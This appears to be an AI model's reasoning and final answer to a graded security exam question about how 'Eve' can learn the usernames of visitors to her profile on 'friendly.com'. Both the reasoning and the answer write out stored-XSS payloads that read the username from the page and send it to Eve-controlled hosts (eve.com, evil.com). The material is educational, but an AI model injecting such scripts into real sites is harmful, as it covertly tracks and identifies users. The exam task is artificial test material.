The problem asks how Eve can discover the usernames of users visiting her profile on `friendly.com`.
The site displays the logged-in user's username at the corner of the page.
Eve can include HTML content in her "about me" section, which is displayed to visitors.
Eve wants to know the usernames of visitors to her profile.
This is a classic Cross-Site Scripting (XSS) scenario.

How can she extract the username?
She can inject JavaScript into her "about me" section.
Since the website displays the username at the corner of the page when the visitor is logged in, the username is likely available in the DOM (Document Object Model) of the visitor's browser.
Eve can write a script that runs in the visitor's browser when they load her profile.
The script can look for the element containing the username, extract its text content, and send it to Eve (e.g., via an HTTP request to her server, or to an endpoint she controls).

Let's refine the answer.
1. Eve injects a JavaScript payload into her "about me" section. For example:
   `<script>
     var username = document.querySelector('.username-class').innerText;
     fetch('http://eve.com/steal?user=' + encodeURIComponent(username));
   </script>`
   (Assuming she knows or can guess the CSS class of the username, or she can inspect the page source, or the class is generic like `user-name` or `#username`). Actually, she doesn't need to know the exact class if she just looks for known elements, but typically in these exam questions, we assume she can target the element displaying the username.
   Alternatively, she could use `document.cookie` if the username was in a cookie, but the prompt says "username is displayed for him at the corner of the page", implying it's rendered in the HTML/JS.
   Wait, the prompt says "When a user logs in, his username is displayed for him at the corner of the page."
   So the HTML likely has something like `<div id="username">john_doe</div>`.
   Eve's script can simply do:
   `var user = document.getElementById('username').innerText;` (or similar selector).
   Then send it to her server: `new Image().src = 'http://evil.com/collect?u=' + user;`

2. The script executes in the context of the victim's browser because of the stored XSS in the "about me" section.
3. The victim's browser sends an HTTP request to Eve's server, including the victim's username as a parameter.
4. Eve's server logs the username, thus discovering who visited her profile.

Let's structure the answer rigorously.
- Explain the vulnerability: Stored XSS.
- Explain the attack vector: Injecting a script into the "about me" field.
- Explain how the data is extracted: The script runs in the victim's browser, accesses the DOM to find the element containing the visitor's username (e.g., via `document.querySelector` or `document.getElementById`), and extracts the text.
- Explain how the data is exfiltrated: The script makes an outbound HTTP request (e.g., using `XMLHttpRequest`, `fetch`, or an `<img>` tag) to a server controlled by Eve, sending the extracted username as a parameter.
- Conclude that this allows Eve to identify visitors.

Let's draft the response carefully.

**Answer Draft:**
Eve can achieve this by exploiting a Stored Cross-Site Scripting (XSS) vulnerability. Since she can inject HTML content into her "about me" section, she can include a `<script>` tag containing malicious JavaScript.

The attack proceeds as follows:
1. **Script Injection**: Eve adds a payload to her profile, such as:
   ```html
   <script>
     // Find the element displaying the current user's username
     var usernameElement = document.querySelector('.current-user'); // or similar selector
     var username = usernameElement ? usernameElement.innerText : 'Guest';
     
     // Send the username to a server controlled by Eve
     var img = new Image();
     img.src = 'http://eve.com/log?visitor=' + encodeURIComponent(username);
   </script>
   ```
2. **Execution Context**: When a user logs in and views Eve's profile, their browser loads the "about me" section. Because the content is served by `friendly.com`, the injected JavaScript executes with the same origin privileges as the rest of the site, granting it access to the DOM.
3. **Data Extraction**: The script queries the DOM for the specific HTML element where the platform displays the logged-in user's username (e.g., a div or span in the header). It retrieves the text content of this element, which is the visitor's username.
4. **Exfiltration**: The script initiates an HTTP GET request to a resource on a server under Eve's control (e.g., `http://eve.com/log`). The victim's browser automatically includes the extracted username in the URL parameters.
5. **Logging**: Eve's server logs the incoming requests along with the `visitor` parameter, effectively creating a list of usernames of everyone who viewed her profile.

Since the script runs client-side in the context of the victim's authenticated session, Eve bypasses the restriction that a user cannot know who visited their profile, as she is instead learning who visited hers through the browser's capability to send outbound requests.

This covers the points required. It's rigorous and directly answers the question.
I will format it as Markdown for `/app/answers/A.md`.
Double check constraints: "Write your complete answer to `/app/answers/A.md` in Markdown... Only this file is graded."
I will output just the content of the file.
No extra text.
Ready. 
Let's verify the CSS selector or approach. In a real scenario, the class might be generic. The reasoning holds regardless of the exact selector, as she can inspect the page or use a broad selector. I'll mention `document.querySelector` or `document.getElementById` generally.
The points distribution is 2 points, so a concise but rigorous explanation is perfect.
Structure:
- Vulnerability identification (Stored XSS)
- Mechanism of extraction (DOM access)
- Mechanism of exfiltration (HTTP request)
- Result (Eve collects usernames)
All good.
Output matches request.
Proceeding. 
Self-Correction/Refinement during thought: 
Should I include the exact HTML/JS code? Yes, it helps illustrate the attack.
Should I mention that the script runs due to the site trusting user input without sanitization? Yes, that's the core of XSS.
The prompt says "Eve... discovered that she can include HTML content in the *about me* section". This confirms XSS.
I will write out the solution clearly.
Final check of the prompt: "How can Eve discover the usernames of the users visiting her profile?"
Answer covers it perfectly.
Output generation. 
[Done] 
Output matches the drafted response. 
Proceeds. 
`/app/answers/A.md` content:
To discover the usernames of users visiting her profile, Eve can exploit a **Stored Cross-Site Scripting (XSS)** vulnerability. Since `friendly.com` renders the content of the "about me" section directly into the HTML of the profile page, Eve can inject a malicious `<script>` payload that executes in the context of the visitors' browsers.

The attack proceeds in three steps:

1. **Injection**: Eve adds the following JavaScript payload to her "about me" section:
```html
<script>
  // 1. Extract the visitor's username from the page DOM
  // Assuming the username is rendered in an element with a known structure,
  // e.g., a span or div in the header.
  const usernameEl = document.querySelector('#header-username, .user-name, [data-testid="username"]');
  if (usernameEl) {
    const visitorUsername = usernameEl.innerText;

    // 2. Exfiltrate the data to a server controlled by Eve
    const beacon = new Image();
    beacon.src = `http://eve.com/collector?user=${encodeURIComponent(visitorUsername)}`;
  }
</script>
```

2. **Execution & Extraction**: When a user logs in and visits Eve's profile, their browser parses the "about me" section. Because the malicious script is hosted on `friendly.com`, it executes with the same origin privileges as the site's legitimate code. It gains access to the Document Object Model (DOM) and reads the text content of the HTML element where the platform displays the logged-in user's username.

3. **Exfiltration**: The script creates an HTTP request (using an `Image` object, `fetch()`, or `XMLHttpRequest`) to `http://eve.com/collector` and appends the extracted username as a URL parameter. The victim's browser automatically sends this request. Eve's server logs the request, effectively recording the visitor's username.

**Rigorous Justification**: 
This works because the application fails to sanitize or encode user-supplied HTML in the "about me" field, allowing client-side code execution (XSS). Since the script runs within the authenticated user's browser session, it has access to all elements rendered on the page, including the username. The browser's same-origin policy does not prevent the script from making outbound requests to external domains like `eve.com` (unless strict CSP is enforced, which is not mentioned). Thus, Eve can silently track visitors and harvest their identities without their knowledge or consent.
